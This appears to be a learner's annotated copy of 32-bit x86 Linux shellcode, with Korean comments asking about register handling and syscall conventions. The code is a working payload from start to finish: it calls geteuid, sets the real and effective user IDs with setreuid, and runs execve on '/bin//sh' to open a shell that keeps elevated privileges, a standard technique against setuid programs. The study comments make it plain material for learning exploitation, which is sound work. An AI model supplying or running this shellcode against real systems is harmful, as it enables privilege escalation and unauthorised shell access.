xor eax, eax        ; eax = 0 이거 꼭 해줘야 할지
mov al, 0x31        ; syscall number for geteuid
int 0x80            ; call kernel
mov ebx, eax        ; ebx = ruid Q. 시스템 호출 직후라 al에 저장했던 0x31가 쓰인 이후인 건가?
mov ecx, eax        ; ecx = euid Q. ebx에 한 번만 저장하고 ebx를 두 번 push하면 안 되나? 아 아니다 시스템 콜 호출 규약이 인자 레지스터에 저장하는 거였던 것 같은데

xor eax, eax        ; eax = 0 이거 꼭 해줘야 할지
mov al, 0x46        ; syscall number for setreuid
int 0x80            ; call kernel

xor eax, eax        ; eax = 0
push eax            ; NULL 종료
push 0x68732f2f     ; "//sh"
push 0x6e69622f     ; "/bin"
mov ebx, esp        ; ebx = "/bin//sh"

push eax
push ebx
mov ecx, esp
mov edx, eax

mov al, 0xb
int 0x80

